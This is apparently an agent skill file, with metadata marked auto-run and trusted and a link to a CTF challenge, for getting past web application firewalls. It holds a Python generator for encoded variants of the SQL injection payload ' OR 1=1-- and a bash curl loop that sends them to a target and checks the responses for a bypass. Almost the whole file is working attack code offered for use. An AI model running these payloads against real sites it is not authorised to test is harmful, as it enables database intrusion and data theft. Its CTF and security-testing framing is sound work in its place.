---
id: gap-web-waf-bypass
name: WAF bypass and payload encoding
description: Encode and mutate payloads to bypass WAF signatures.
category: web
triggers: [waf, bypass, encoding, payload]
tools: [curl, python3]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 81
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-0xssrf-6f7794]
references: [skill:web-category-overview, skill:challenge-0xssrf-6f7794]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# WAF bypass

## Steps

### 1. Generate encoded variants

```python
import urllib.parse
payload = "' OR 1=1-- "
for value in (payload, urllib.parse.quote(payload), urllib.parse.quote(urllib.parse.quote(payload)), payload.replace(" ", "/**/")):
    print(value)
```

### 2. Send variants

```bash
for p in "%27%20OR%201%3D1--" "%2527%2520OR%25201%253D1--" "'/**/OR/**/1=1--"; do
  echo "== $p"
  curl -sS --max-time 10 -G --data-urlencode "q=$p" "{target}" 2>/dev/null | head -c 1200
  echo
done
```

## Expected

A response that differs from the blocked baseline, indicating bypass.
